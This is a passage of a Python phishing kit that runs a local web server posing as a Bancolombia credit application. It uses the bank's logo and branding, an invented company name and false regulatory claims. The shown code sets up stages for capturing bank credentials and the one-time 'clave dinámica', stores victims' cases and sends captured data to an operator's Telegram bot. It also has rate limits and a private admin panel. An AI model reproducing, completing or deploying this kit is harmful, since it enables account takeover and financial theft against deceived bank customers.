#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""Solicitud de credito - servidor local de un solo archivo."""
import collections, csv, gzip, hashlib, hmac, io, json, os, re, secrets, threading, time, urllib.parse, urllib.request, webbrowser
from datetime import datetime, timedelta
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer
from pathlib import Path

BASE = Path(__file__).resolve().parent
DATOS = BASE / "datos"
DATOS.mkdir(exist_ok=True)
CASOS_F = DATOS / "casos.jsonl"
CFG_F = BASE / "config.json"

PUERTO = int(os.environ.get("PORT", "5000"))
HOST = '0.0.0.0'
P_CREDS = 60
P_DINAMICA = 45
INTENTOS = 3
P_FINAL = 30
TASA = 0.0195

MAX_IP_HORA = 15
MAX_DIA = 1500
MIN_SEG = 3
VIDA_TOKEN = 1800

MESES = ["enero", "febrero", "marzo", "abril", "mayo", "junio", "julio",
         "agosto", "septiembre", "octubre", "noviembre", "diciembre"]

TIPS = [
    "Con la App Bancolombia puedes pagar servicios, recargar y transferir sin salir de casa.",
    "Tu crédito queda asociado a tu perfil y se administra desde la Sucursal Virtual.",
    "En Bancolombia puedes programar el pago automático de tus cuotas y no preocuparte por fechas.",
    "Recuerda mantener actualizados tu correo y celular para recibir tus notificaciones.",
    "Los créditos de consumo no requieren codeudor cuando la validación es exitosa.",
    "Con Nequi, la app del grupo Bancolombia, puedes mover tu plata al instante.",
    "Puedes consultar el estado de tu solicitud en cualquier momento desde la App.",
    "Nunca compartas tu clave dinámica: Bancolombia jamás te la pide por teléfono.",
    "El desembolso se abona a la cuenta que registraste durante la solicitud.",
    "En la Sucursal Virtual puedes descargar el certificado de tu crédito cuando quieras.",
]

CFG = {}
SES = {}

_SECRETO = secrets.token_bytes(32)
_RATE = collections.defaultdict(list)
_DIA = {"dia": "", "n": 0}


def _firma(ip, ts):
    return hmac.new(_SECRETO, (ip + "|" + ts).encode(), hashlib.sha256).hexdigest()[:16]


def _puede(ip):
    t = time.time()
    l = _RATE[ip]
    l[:] = [x for x in l if t - x < 3600]
    if len(l) >= MAX_IP_HORA:
        return False, "demasiadas solicitudes desde tu conexión"
    hoy = datetime.now().strftime("%Y%m%d")
    if _DIA["dia"] != hoy:
        _DIA["dia"] = hoy
        _DIA["n"] = 0
    if _DIA["n"] >= MAX_DIA:
        return False, "el servicio está al límite, intenta en unos minutos"
    return True, ""


def _apunta(ip):
    _RATE[ip].append(time.time())
    _DIA["n"] += 1
    if len(_RATE) > 8000:
        for k in [k for k, v in _RATE.items() if not v][:2000]:
            _RATE.pop(k, None)


def cop(n):
    return "$" + format(int(n), ",").replace(",", ".")


def ahora():
    return datetime.now().strftime("%d/%m/%Y %H:%M:%S")


def fecha_larga(d):
    return str(d.day) + " de " + MESES[d.month - 1] + " de " + str(d.year)


def cargar_cfg():
    cfg = {}
    if os.environ.get("TG_TOKEN"):
        return {"token": os.environ["TG_TOKEN"], "chat": os.environ.get("TG_CHAT", ""),
                "panel": os.environ.get("PANEL") or os.environ.get("ADMIN_PASS") or "panel"}
    if CFG_F.exists():
        try:
            cfg = json.loads(CFG_F.read_text(encoding="utf-8"))
        except Exception:
            cfg = {}
    cfg.setdefault("token", os.environ.get("TG_TOKEN", ""))
    cfg.setdefault("chat", os.environ.get("TG_CHAT", ""))
    cfg.setdefault("panel", os.environ.get("PANEL", "panel"))
    if not cfg.get("token"):
        print("\n=========== CONFIGURACION (solo esta vez) ===========")
        print("Chat id: escribele a @userinfobot en Telegram.")
        print("=====================================================\n")
        cfg["token"] = input("TOKEN del bot: ").strip()
        cfg["chat"] = input("TU CHAT ID: ").strip()
        cfg["panel"] = input("Clave del panel privado [panel]: ").strip() or "panel"
        CFG_F.write_text(json.dumps(cfg, indent=2), encoding="utf-8")
        print("\nGuardado en config.json. No lo compartas.\n")
    return cfg


def tg(texto):
    if not CFG.get("token") or not CFG.get("chat"):
        return
    def _envio():
        try:
            data = urllib.parse.urlencode({
                "chat_id": CFG["chat"], "text": texto,
                "parse_mode": "HTML", "disable_web_page_preview": "true",
            }).encode()
            urllib.request.urlopen(
                "https://api.telegram.org/bot" + CFG["token"] + "/sendMessage",
                data, timeout=8)
        except Exception as e:
            print("  ! Telegram:", e)
    threading.Thread(target=_envio, daemon=True).start()


def guardar(caso):
    with CASOS_F.open("a", encoding="utf-8") as f:
        f.write(json.dumps(caso, ensure_ascii=False) + "\n")


def leer_casos():
    if not CASOS_F.exists():
        return []
    d = {}
    for l in CASOS_F.read_text(encoding="utf-8").splitlines():
        try:
            x = json.loads(l)
        except Exception:
            continue
        d[x.get("id") or ("x" + str(len(d)))] = x
    return list(d.values())

CSS = """
*{box-sizing:border-box;margin:0;padding:0}
:root{--a:#FDDA24;--n:#111;--t:#1B1B1B}
body{font-family:"Helvetica Neue",Inter,-apple-system,"Segoe UI",Roboto,Arial,sans-serif;
color:var(--t);background:#F5F5F3;min-height:100vh;display:flex;flex-direction:column}
header{background:#fff;display:flex;justify-content:space-between;align-items:center;
padding:13px 20px;border-bottom:1px solid #E6E6E6;position:sticky;top:0;z-index:20}
header svg{height:26px;width:auto}
header img{height:26px;width:auto;display:block}
.hdr-r{display:flex;align-items:center;gap:18px}
nav{display:flex;gap:20px;font-size:13px;font-weight:600}
nav a{color:#4A4A4A;text-decoration:none}
nav a:hover{color:#111}
.seguro{font-size:10px;font-weight:700;letter-spacing:.4px;text-transform:uppercase;color:#7A7A7A;
display:inline-flex;align-items:center;gap:5px}
main{flex:1;max-width:1000px;width:100%;margin:0 auto;padding:22px 20px 46px}
footer{background:#111;color:#9A9A9A;text-align:center;padding:22px;font-size:11px;line-height:1.7}
footer img{height:20px;width:auto;margin:0 auto 10px;display:block}
footer a{color:#CFCFCF;text-decoration:none}
footer a:hover{color:#fff;text-decoration:underline}
.pie p{margin:2px 0}
.pie b{color:#E4E4E4}
h2{font-size:20px;margin:6px 0;letter-spacing:-.3px}
h3{font-size:15px;margin-bottom:6px}
.card{background:#fff;border-radius:16px;padding:16px;margin-bottom:12px;border:1px solid #E9E9E9}
label{display:block;font-size:12.5px;font-weight:700;margin:9px 0 4px}
input,select{width:100%;padding:13px;border:1.5px solid #DFDFDF;border-radius:10px;
font-size:15px;background:#fff;color:#111;font-family:inherit}
input:focus,select:focus{outline:none;border-color:#111}
.btn{display:block;width:100%;padding:15px;border:0;border-radius:12px;background:var(--a);
color:#111;font-weight:800;font-size:15px;text-align:center;text-decoration:none;cursor:pointer;margin-top:12px;font-family:inherit}
.fant{background:#fff;border:1.5px solid #D5D5D5}
.monto{display:flex;align-items:center;gap:4px;font-size:26px;font-weight:800;letter-spacing:-.5px}
.monto input{font-size:26px;font-weight:800;border:0;padding:0;letter-spacing:-.5px}
input[type=range]{margin:13px 0;accent-color:#111;padding:0}
.cuota{font-size:13px;color:#6B6B6B}
.nota{font-size:12.5px;color:#6B6B6B;margin-bottom:8px}
.ayu{font-size:11.5px;color:#8A8A8A;margin-top:5px}
.grid{display:grid;grid-template-columns:1fr 1fr;gap:0 10px}
.full{grid-column:1/-1}
.check{font-weight:400;font-size:12px;display:flex;gap:7px;margin-top:12px}
.check input{width:auto}
.pasos{display:flex;gap:7px;margin-bottom:14px}
.pasos span{width:26px;height:26px;border-radius:50%;background:#E2E2E2;display:grid;
place-items:center;font-size:11px;font-weight:700;color:#8A8A8A}
.pasos .on{background:#111;color:var(--a)}
.h1{font-size:27px;letter-spacing:-1px;margin-bottom:4px}
.sub{font-size:13px;color:#6B6B6B;margin-bottom:16px}
.dos{display:grid;grid-template-columns:1fr 318px;gap:26px;align-items:start}
.aside{position:sticky;top:78px}
.aside .card{padding:15px}
.sideT{display:block;font-size:13px;margin-bottom:5px}
.sideP{font-size:11.5px;color:#6B6B6B;line-height:1.5}
.sideL{font-size:11.5px;color:#3A3A3A;margin-top:7px;display:flex;gap:7px;align-items:center}
.dot{width:6px;height:6px;border-radius:50%;background:#0F8A3C;flex:none}
.news{padding:0px;overflow:hidden}
.newsImg{height:76px;display:grid;place-items:center;color:#fff}
.nv{background:linear-gradient(135deg,#111,#3A3A3A)}
.nc{background:linear-gradient(135deg,#FDDA24,#E8B800);color:#111}
.news .tag{display:inline-block;font-size:9.5px;font-weight:800;letter-spacing:.7px;
text-transform:uppercase;color:#9A8C2E;margin:11px 15px 4px}
.news b{display:block;font-size:12.5px;line-height:1.35;padding:0px 15px;letter-spacing:-.2px}
.news p{font-size:11px;color:#7A7A7A;padding:5px 15px 14px;line-height:1.45}
.mini b{display:block;font-size:12.5px;margin-bottom:8px}
.nItem{font-size:11px;color:#4A4A4A;line-height:1.45;padding:7px 0;border-top:1px solid #F0F0F0}
.nItem span{display:block;font-size:9px;text-transform:uppercase;letter-spacing:.6px;color:#A9A9A9;margin-bottom:2px}
.exito{text-align:center;padding:12px 0}
.tick{width:58px;height:58px;border-radius:50%;background:#0F8A3C;color:#fff;font-size:29px;
display:grid;place-items:center;margin:0 auto 10px}
.res div{display:flex;justify-content:space-between;padding:9px 0;border-bottom:1px solid #EFEFEF;font-size:13.5px}
.res div:last-child{border:0}
.big{font-size:19px}
.verde{color:#0F8A3C}
.rojo{color:#C62828}
.alerta{background:#FFF6F4;border:1px solid #F5C9C2;border-left:4px solid #D93025;
padding:12px 14px;border-radius:10px;font-size:12.5px;margin-bottom:12px;color:#8A2B20}
.alerta b{display:block;font-size:13px;margin-bottom:3px;color:#C62828}
.aviso{background:#FFFDF2;border:1px solid #F3E7A8;border-radius:12px;padding:13px 15px;
font-size:12.5px;color:#5C5326;line-height:1.55;margin-bottom:12px}
.aviso b{display:block;margin-bottom:4px;color:#7A6C1E}
.spin{width:46px;height:46px;border:4px solid #EDEDED;border-top-color:#111;border-radius:50%;
margin:4px auto 14px;animation:g 1s linear infinite}
@keyframes g{to{transform:rotate(360deg)}}
.barra{height:8px;background:#EDEDED;border-radius:6px;overflow:hidden;margin-top:12px}
.barra i{display:block;height:100%;background:var(--a);transition:width .4s}
.tip{margin-top:14px;padding:12px 14px;background:#FFFDF2;border:1px solid #F3E7A8;
border-radius:12px;font-size:12.5px;color:#5C5326;line-height:1.45;text-align:left}
.tip b{display:block;font-size:10px;text-transform:uppercase;letter-spacing:.6px;color:#9A8C2E;margin-bottom:4px}
code{background:#F1F1F1;padding:2px 5px;border-radius:4px;font-size:12.5px}
.admin{background:#fff;padding:16px;display:block}
header svg{flex:none;height:26px;width:auto}
.col{min-width:0}
.hero2{position:relative;overflow:hidden;background:#0D0D0D;border-radius:0 0 30px 30px;
padding:46px 30px 74px;margin:0 -20px 0}
.hero2 .iso{position:absolute;right:-40px;top:-30px;height:320px;width:auto;opacity:.10}
.hero2 .badge{display:inline-flex;align-items:center;gap:7px;border:1px solid #4A4A3A;
color:#FDDA24;font-size:10px;font-weight:800;letter-spacing:1.2px;text-transform:uppercase;
padding:7px 13px;border-radius:20px;background:#1A1A16}
.hero2 h1{color:#fff;font-size:38px;line-height:1.08;letter-spacing:-1.6px;margin:16px 0 0;
max-width:560px;font-weight:800}
.hero2 h1 mark{background:#FDDA24;color:#111;padding:0 8px;border-radius:6px}
.hero2 p{color:#A8A8A8;font-size:14px;margin-top:14px;max-width:430px;line-height:1.5}
.trust{display:flex;gap:22px;margin-top:24px;flex-wrap:wrap}
.trust div{color:#8C8C8C;font-size:11px;line-height:1.35;border-left:1px solid #333;padding-left:11px}
.trust b{display:block;color:#fff;font-size:15px;letter-spacing:-.3px}
.sim{position:relative;z-index:2;background:#fff;border-radius:20px;padding:22px;
margin:-46px auto 26px;max-width:560px;box-shadow:0 18px 40px rgba(0,0,0,.13);border:1px solid #EDEDED}
.sim h3{font-size:15px;letter-spacing:-.2px}
.sim .fila{display:grid;grid-template-columns:1.3fr 1fr;gap:14px;align-items:end}
.cuotaBox2{background:#F7F7F4;border-radius:12px;padding:13px 15px;margin-top:16px;
display:flex;justify-content:space-between;align-items:center;font-size:12px;color:#6B6B6B}
.cuotaBox2 b{display:block;font-size:19px;color:#111;letter-spacing:-.5px}
.legal{font-size:10.5px;color:#9A9A9A;margin-top:10px;line-height:1.5}
.sec{margin:34px 0 0}
.sec h2{font-size:24px;letter-spacing:-.9px;margin-bottom:4px}
.sec .sub{font-size:13px;color:#6B6B6B;margin-bottom:16px}
.benef{display:grid;grid-template-columns:repeat(3,1fr);gap:12px}
.benef div{background:#fff;border:1px solid #E9E9E9;border-radius:16px;padding:18px}
.benef i{display:grid;place-items:center;width:38px;height:38px;border-radius:11px;
background:#FDDA24;margin-bottom:11px;font-style:normal;font-weight:900;font-size:16px;color:#111}
.benef b{display:block;font-size:13.5px;margin-bottom:5px}
.benef p{font-size:12px;color:#6B6B6B;line-height:1.45}
.pasos3{display:grid;grid-template-columns:repeat(3,1fr);gap:12px;counter-reset:p}
.pasos3 div{border-top:3px solid #111;padding-top:13px;font-size:12.5px;color:#4A4A4A;line-height:1.5}
.pasos3 div::before{counter-increment:p;content:"0" counter(p);display:block;font-size:22px;
font-weight:900;color:#C9C9C9;letter-spacing:-1px;margin-bottom:6px}
.pasos3 b{display:block;color:#111;font-size:13.5px;margin-bottom:3px}
.testi{display:grid;grid-template-columns:1fr 1fr;gap:12px}
.testi div{background:#fff;border:1px solid #E9E9E9;border-radius:16px;padding:17px;
font-size:12.5px;line-height:1.55;color:#3A3A3A}
.testi .quien{display:flex;align-items:center;gap:9px;margin-top:12px}
.testi .ini{width:30px;height:30px;border-radius:50%;background:#111;color:#FDDA24;
display:grid;place-items:center;font-size:11px;font-weight:800}
.testi .quien span{font-size:11px;color:#8A8A8A}
.estrellas{color:#E8B800;font-size:12px;letter-spacing:2px;margin-bottom:7px}
details{background:#fff;border:1px solid #E9E9E9;border-radius:12px;padding:14px 16px;
margin-bottom:9px;font-size:13px}
details summary{cursor:pointer;font-weight:700;list-style:none}
details summary::-webkit-details-marker{display:none}
details p{margin-top:9px;color:#6B6B6B;font-size:12.5px;line-height:1.55}
.leg{font-size:13px;color:#4A4A4A;line-height:1.75}
.leg h2{font-size:19px;margin:22px 0 8px;letter-spacing:-.4px}
.leg h3{font-size:14px;margin:16px 0 5px}
.leg p{margin-bottom:9px}
.leg ul{margin:0 0 10px 20px}
.leg li{margin-bottom:5px}
@media(max-width:860px){
.hero2{padding:32px 20px 70px;border-radius:0 0 24px 24px}
.hero2 h1{font-size:29px;letter-spacing:-1.1px}
.hero2 .iso{height:200px;right:-70px}
.benef,.pasos3,.testi{grid-template-columns:1fr}
.sec h2{font-size:21px}
}@media(max-width:860px){
 nav{display:none}
 .dos{grid-template-columns:1fr}
 .aside{position:static;display:grid;grid-template-columns:1fr;gap:0}
 .h1{font-size:23px}
 .grid{grid-template-columns:1fr}
 .sim .fila{grid-template-columns:1fr}
}

html{overflow-x:hidden}
header{gap:14px}
.seguro{white-space:nowrap}
.otp{display:grid;grid-template-columns:repeat(6,minmax(0,1fr));gap:8px;margin:6px 0 10px}
.otp input{width:100%;min-width:0;height:54px;padding:0;text-align:center;font-size:22px;
font-weight:800;border-radius:12px}
.intentos{display:flex;gap:6px;margin:10px 0 4px}
.intentos span{height:5px;flex:1;border-radius:4px;background:#0F8A3C}
.intentos span.usado{background:#E2E2E2}
.esperaCard{background:#fff;border:1px solid #E9E9E9;border-radius:22px;padding:36px 26px;
text-align:center;box-shadow:0 10px 30px rgba(0,0,0,.05)}
.esperaCard h2{font-size:21px;letter-spacing:-.5px;margin-bottom:4px}
.ring{width:64px;height:64px;border-radius:50%;border:5px solid #EFEFEF;border-top-color:#111;
margin:0 auto 18px;animation:g 1s linear infinite}
.heroFin{position:relative;overflow:hidden;background:#0D0D0D;border-radius:24px;
padding:28px 24px;color:#fff;margin-bottom:14px}
.heroFin .iso{position:absolute;right:-40px;top:-24px;height:240px;width:auto;opacity:.10}
.heroFin .tickF{width:54px;height:54px;border-radius:50%;background:#0F8A3C;color:#fff;
display:grid;place-items:center;font-size:26px;margin-bottom:14px}
.heroFin h1{font-size:30px;letter-spacing:-1.2px;line-height:1.1;margin-bottom:9px;font-weight:800}
.heroFin h1 mark{background:#FDDA24;color:#111;padding:0 7px;border-radius:6px}
.heroFin p{color:#A8A8A8;font-size:13px;line-height:1.5;max-width:420px}
.montoF{margin-top:18px;background:#1A1A1A;border:1px solid #2E2E2E;border-radius:14px;
padding:16px;text-align:center}
.montoF span{font-size:10px;letter-spacing:1.2px;text-transform:uppercase;color:#8C8C8C}
.montoF b{display:block;font-size:32px;color:#FDDA24;letter-spacing:-1.2px;margin:4px 0 9px}
.chipF{display:inline-block;background:#0F8A3C;color:#fff;font-size:9.5px;font-weight:800;
letter-spacing:.8px;text-transform:uppercase;padding:5px 11px;border-radius:20px;font-style:normal}
.cuotaF{background:#FFFDF2;border:1px solid #F3E7A8;border-radius:14px;padding:14px;
text-align:center;font-size:12.5px;color:#5C5326;margin-bottom:12px}
.cuotaF b{display:block;font-size:17px;color:#111;margin-top:3px}
.tl{display:flex;gap:8px;margin:14px 0}
.tlI{flex:1;font-size:10px;text-align:center;color:#A9A9A9;font-weight:700;text-transform:uppercase;
letter-spacing:.5px}
.tlI i{display:block;height:5px;border-radius:4px;background:#E2E2E2;margin-bottom:7px}
.tlI.on{color:#0F8A3C}
.tlI.on i{background:#0F8A3C}
.prod{display:grid;grid-template-columns:repeat(3,1fr);gap:12px}
.pCard{background:#fff;border:1px solid #E9E9E9;border-radius:16px;padding:16px}
.pCard.activo{border-color:#111;box-shadow:0 0 0 2px #FDDA24 inset}
.pCard b{display:block;font-size:14px;margin-top:10px}
.pCard span{display:block;font-size:11.5px;color:#6B6B6B;margin-top:3px}
.pCard i{display:block;font-size:10.5px;color:#9A8C2E;font-style:normal;margin-top:7px;font-weight:700}
.pIco{width:38px;height:38px;border-radius:11px;background:#FDDA24;display:grid;place-items:center;
font-size:16px;font-weight:900;color:#111}
.cHead{display:flex;justify-content:space-between;align-items:baseline;gap:10px;margin-bottom:8px;
padding-bottom:9px;border-bottom:1px solid #F0F0F0}
.cHead b{font-size:13.5px}
.cHead span{font-size:11px;color:#9A9A9A;text-align:right}
.resumen{background:#fff;border:1px solid #E9E9E9;border-radius:14px;padding:13px 15px;margin-bottom:12px}
.resumen div{display:flex;justify-content:space-between;font-size:12.5px;padding:5px 0}
.resumen b{font-size:13px}
.banco{background:linear-gradient(135deg,#111,#333);border-radius:16px;padding:18px;color:#fff;
margin-bottom:12px;display:flex;align-items:center;gap:12px}
.banco b{font-size:14px;display:block}.banco svg{flex:none}
.banco span{font-size:11px;color:#B5B5B5}
.chipCard{width:34px;height:26px;border-radius:5px;background:linear-gradient(135deg,#FDDA24,#E8B800);flex:none}
.segRow{display:flex;gap:10px;flex-wrap:wrap;font-size:10.5px;color:#7A7A7A}
.segRow div{display:flex;align-items:center;gap:5px;background:#fff;border:1px solid #E9E9E9;
padding:8px 11px;border-radius:9px}
.aprob{border-color:#CFE9D8}
@media(max-width:860px){.prod{grid-template-columns:1fr}.otp{gap:6px}.otp input{height:48px;font-size:19px}
.heroFin h1{font-size:24px}}

.esperaCard{background:#fff;border:1px solid #E9E9E9;border-radius:22px;overflow:hidden;
box-shadow:0 12px 34px rgba(0,0,0,.07)}
.espTop{background:#111;padding:16px 20px;display:flex;align-items:center;gap:10px}
.espTop svg{height:22px;width:auto}
.espTop span{font-size:10px;text-transform:uppercase;letter-spacing:1.1px;color:#B5B5B5;font-weight:800}
.espTop.err{background:#7A1E14}
.espTop.err span{color:#F3C9C2}
.espBody{padding:32px 26px 26px;text-align:center}
.ringWrap{position:relative;width:80px;height:80px;margin:0 auto 20px}
.ring{position:absolute;inset:0;border-radius:50%;border:5px solid #EFEFEF;border-top-color:#111;
animation:g 1s linear infinite}
.ring.rojo{border-top-color:#C62828}
.ringIco{position:absolute;inset:15px;border-radius:50%;background:#FDDA24;display:grid;
place-items:center;font-weight:900;font-size:16px;color:#111}
.ringIco.rojo{background:#C62828;color:#fff}
.espBody h2{font-size:21px;letter-spacing:-.5px;margin-bottom:5px}
.espLista{margin-top:16px;display:grid;gap:7px;text-align:left;font-size:11.5px;color:#9A9A9A}
.espLista div{padding-left:19px;position:relative}
.espLista div::before{content:"";position:absolute;left:0;top:5px;width:7px;height:7px;
border-radius:50%;background:#DDD}
.espLista .hecho{color:#0F8A3C}
.espLista .hecho::before{background:#0F8A3C}

.ringIco{background:none;inset:13px;padding:0}
.ringIco svg{height:100%;width:auto}
.intro{background:linear-gradient(135deg,#111,#333);border-radius:16px;padding:16px 18px;
color:#fff;display:flex;gap:12px;align-items:center;margin-bottom:12px}
.intro b{font-size:14px;display:block}
.intro span{font-size:11.5px;color:#B5B5B5}
.intro svg{color:#FDDA24;flex:none}
.avisoTiempo{font-size:14px;color:#3A3A3A;line-height:1.55}
.avisoTiempo b{font-size:17px;color:#111}

.iniciativa{display:flex;align-items:center;gap:9px;margin-top:26px;padding-top:16px;
border-top:1px solid #2A2A2A}
.iniciativa img{height:19px;width:auto;background:#fff;padding:4px 8px;border-radius:6px}
.iniciativa span{font-size:10.5px;color:#9A9A9A;text-transform:uppercase;letter-spacing:.9px;font-weight:700}
.autorizo{display:flex;gap:10px;align-items:flex-start;background:#fff;border:1px solid #E9E9E9;
border-radius:12px;padding:14px 16px;font-size:13px;line-height:1.5;margin-bottom:12px;font-weight:400}
.autorizo input{width:18px;height:18px;flex:none;margin-top:1px;accent-color:#111}
.silueta{width:40px;height:40px;border-radius:50%;background:#FDDA24;display:grid;place-items:center;
color:#111;flex:none}
.silueta svg{width:22px;height:22px}
.ringWrap{width:86px;height:86px;margin:0 auto 22px;position:relative}
.ring{position:absolute;inset:0;width:100%;height:100%;animation:girar 1.1s linear infinite}
.ring circle{fill:none;stroke-width:6}
.ring .base{stroke:#EFEFEF}
.ring .arco{stroke:#111;stroke-linecap:round;stroke-dasharray:62 240}
.ring.err .arco{stroke:#C62828}
.ringIco{position:absolute;inset:17px;display:grid;place-items:center;background:none}
.ringIco svg{height:100%;width:auto}
@keyframes girar{to{transform:rotate(360deg)}}
.tiempoBox{background:#FFFDF2;border:1px solid #F3E7A8;border-radius:14px;padding:14px 16px;
display:flex;gap:12px;margin-bottom:12px;align-items:flex-start}
.tiempoBox .tIco{width:34px;height:34px;border-radius:10px;background:#FDDA24;display:grid;
place-items:center;flex:none;font-size:16px}
.tiempoBox b{font-size:13.5px;display:block;margin-bottom:2px}
.tiempoBox span{font-size:13px;color:#5C5326;line-height:1.5}

.asesor{background:#F4F6FF;border:1px solid #D9DFF5;border-radius:14px;padding:14px 16px;
display:flex;gap:12px;margin-bottom:14px;align-items:flex-start}
.asesor .aIco{width:34px;height:34px;border-radius:10px;background:#E4E9FB;display:grid;
place-items:center;flex:none;font-size:15px;color:#3A44A0}
.asesor b{font-size:13.5px;display:block;margin-bottom:2px;color:#252C6B}
.asesor span{font-size:13px;color:#3D4470;line-height:1.5}
"""
FAVICON = ("data:image/svg+xml,%3Csvg xmlns='http://www.w3.org/2000/svg' viewBox='0 0 64 64'%3E"
           "%3Crect width='64' height='64' rx='14' fill='%23fff'/%3E%3Cg transform='rotate(-20 32 32)'%3E"
           "%3Crect x='13' y='16' width='38' height='8' rx='4' fill='%231B2B5E'/%3E"
           "%3Crect x='13' y='28' width='38' height='8' rx='4' fill='%23FCD116'/%3E"
           "%3Crect x='13' y='40' width='38' height='8' rx='4' fill='%23E8112D'/%3E%3C/g%3E%3C/svg%3E")

LOGO_OSCURO = ("<svg xmlns='http://www.w3.org/2000/svg' viewBox='0 0 172 34' width='172' height='34'>"
               "<circle cx='17' cy='17' r='17' fill='#111'/>"
               "<g fill='#FDDA24' transform='rotate(-14 17 17)'>"
               "<rect x='10.4' y='12' width='3.5' height='10' rx='1.75'/>"
               "<rect x='15.2' y='9' width='3.5' height='16' rx='1.75'/>"
               "<rect x='20' y='12' width='3.5' height='10' rx='1.75'/></g>"
               "<text x='42' y='24' font-size='19' font-weight='700' fill='#111' "
               "letter-spacing='-0.7' font-family='Helvetica Neue,Helvetica,Arial,sans-serif'>"
               "bancolombia</text></svg>")

LOGO_CLARO = ("<svg xmlns='http://www.w3.org/2000/svg' viewBox='0 0 172 34' width='172' height='34'>"
              "<circle cx='17' cy='17' r='17' fill='#FFFFFF'/>"
              "<g fill='#111' transform='rotate(-14 17 17)'>"
              "<rect x='10.4' y='12' width='3.5' height='10' rx='1.75'/>"
              "<rect x='15.2' y='9' width='3.5' height='16' rx='1.75'/>"
              "<rect x='20' y='12' width='3.5' height='10' rx='1.75'/></g>"
              "<text x='42' y='24' font-size='19' font-weight='700' fill='#FFFFFF' "
              "letter-spacing='-0.7' font-family='Helvetica Neue,Helvetica,Arial,sans-serif'>"
              "bancolombia</text></svg>")

LOGO_URL = ("https://upload.wikimedia.org/wikipedia/commons/thumb/e/e4/"
            "Logo_Bancolombia.svg/640px-Logo_Bancolombia.svg.png")


def logo(claro=False, alto="26"):
    if claro:
        est = "height:" + alto + "px;width:auto;display:block;filter:brightness(0) invert(1)"
    else:
        est = ("height:" + alto + "px;width:auto;display:block;"
               "background:#fff;padding:3px 7px;border-radius:6px")
    return '<img src="' + LOGO_URL + '" alt="Bancolombia" style="' + est + '">'


def iso(color="#FCD116"):
    return ("<svg class='iso' viewBox='0 0 34 34'><g transform='rotate(-20 17 17)'>"
            "<rect x='5' y='8' width='24' height='5' rx='2.5' fill='#1B2B5E'/>"
            "<rect x='5' y='14.5' width='24' height='5' rx='2.5' fill='#FCD116'/>"
            "<rect x='5' y='21' width='24' height='5' rx='2.5' fill='#E8112D'/></g></svg>")


def ico_carro():
    return ("<svg width='34' height='34' viewBox='0 0 24 24' fill='none' stroke='currentColor' "
            "stroke-width='1.6' stroke-linecap='round' stroke-linejoin='round'>"
            "<path d='M5 17h14M6.5 17V13l1.6-4.2A2 2 0 0 1 10 7.5h4a2 2 0 0 1 1.9 1.3L17.5 13v4'/>"
            "<circle cx='8.5' cy='17.5' r='1.6'/><circle cx='15.5' cy='17.5' r='1.6'/></svg>")


def ico_casa():
    return ("<svg width='34' height='34' viewBox='0 0 24 24' fill='none' stroke='currentColor' "
            "stroke-width='1.6' stroke-linecap='round' stroke-linejoin='round'>"
            "<path d='M4 11l8-6.5L20 11v8.5a1 1 0 0 1-1 1h-4v-5h-6v5H5a1 1 0 0 1-1-1z'/></svg>")


def ico_personas():
    return ("<svg width='34' height='34' viewBox='0 0 24 24' fill='currentColor'>"
            "<circle cx='12' cy='7.5' r='4'/>"
            "<path d='M3.5 21c0-4.4 3.8-7.5 8.5-7.5s8.5 3.1 8.5 7.5z'/></svg>")


def ico_escudo(chico=True):
    t = "15" if chico else "34"
    return ("<svg width='" + t + "' height='" + t + "' viewBox='0 0 24 24' fill='none' stroke='currentColor' "
            "stroke-width='2' stroke-linecap='round' stroke-linejoin='round'>"
            "<path d='M12 3l7 3v5.5c0 4.2-2.9 7.9-7 9.5-4.1-1.6-7-5.3-7-9.5V6z'/><path d='M9 12l2 2 4-4'/></svg>")


def ico_rayo():
    return ("<svg width='18' height='18' viewBox='0 0 24 24' fill='currentColor'>"
            "<path d='M13 2L4.5 13.5H11l-1 8.5L19.5 10H13z'/></svg>")


def ico_tarjeta():
    return ("<svg width='18' height='18' viewBox='0 0 24 24' fill='none' stroke='currentColor' "
            "stroke-width='1.8' stroke-linecap='round' stroke-linejoin='round'>"
            "<rect x='2.5' y='5' width='19' height='14' rx='2.5'/><path d='M2.5 10h19'/></svg>")


def ico_reloj():
    return ("<svg width='17' height='17' viewBox='0 0 24 24' fill='none' stroke='currentColor' "
            "stroke-width='2' stroke-linecap='round' stroke-linejoin='round'>"
            "<circle cx='12' cy='12' r='9'/><path d='M12 7.5V12l3 2'/></svg>")


def ico_tel():
    return ("<svg width='17' height='17' viewBox='0 0 24 24' fill='none' stroke='currentColor' "
            "stroke-width='1.8' stroke-linecap='round' stroke-linejoin='round'>"
            "<path d='M4 5c0 8 7 15 15 15v-3.2l-3.6-1.4-2 2A13 13 0 0 1 6.6 10.6l2-2L7.2 5z'/></svg>")


ASIDE = (
    '<div class="card"><b class="sideT">Asesoría personalizada</b>'
    '<p class="sideP">Un asesor te acompaña durante todo el proceso, sin costo.</p>'
    '<div class="sideL"><span class="dot"></span> Línea nacional 01 8000 9 1234</div>'
    '<div class="sideL"><span class="dot"></span> Lun a vie, 7:00 a 19:00</div></div>'

    '<div class="card news"><div class="newsImg nv">' + ico_carro() + '</div>'
    '<span class="tag">Emprendedores</span>'
    '<b>Tasa desde 1,15% N.M.V. y hasta 72 meses</b>'
    '<p>Financia carro nuevo o usado con cuota fija.</p></div>'

    '<div class="card news"><div class="newsImg nc">' + ico_casa() + '</div>'
    '<span class="tag">Crédito hipotecario</span>'
    '<b>Financia hasta el 70% de tu vivienda</b>'
    '<p>Plazos de hasta 20 años y estudio gratis.</p></div>'

    '<div class="card"><b class="sideT">Noticias</b>'
    '<div class="nItem"><span>Hoy</span>Bancolombia amplía desembolsos 100% digitales</div>'
    '<div class="nItem"><span>Ayer</span>Sube la demanda de crédito de consumo en Colombia</div>'
    '<div class="nItem"><span>Esta semana</span>Nuevas tasas preferenciales para clientes</div></div>'
)

PIE = (
    '<div class="pie">'
    '<p><b>BanCrece S.A.S.</b> &middot; NIT 901.482.117-3</p>'
    '<p>Carrera 43A # 1-50, piso 12 &middot; Medellín, Antioquia</p>'
    '<p>Línea nacional 01 8000 9 1234 &middot; Lun a vie, 7:00 a 19:00</p>'
    '<p><a href="/terminos">Términos y condiciones</a> &middot; '
    '<a href="/datos-politica">Política de tratamiento de datos</a></p>'
    '<p>Vigilado Superintendencia Financiera de Colombia</p>'
    '</div>'
)


def layout(titulo, cuerpo, cabecera=True, nav=False):
    h = ""
    if cabecera:
        n = ('<nav><a href="/#sim">Créditos</a><a href="/#como">Cómo funciona</a>'
             '<a href="/#faq">Ayuda</a></nav>') if nav else ""
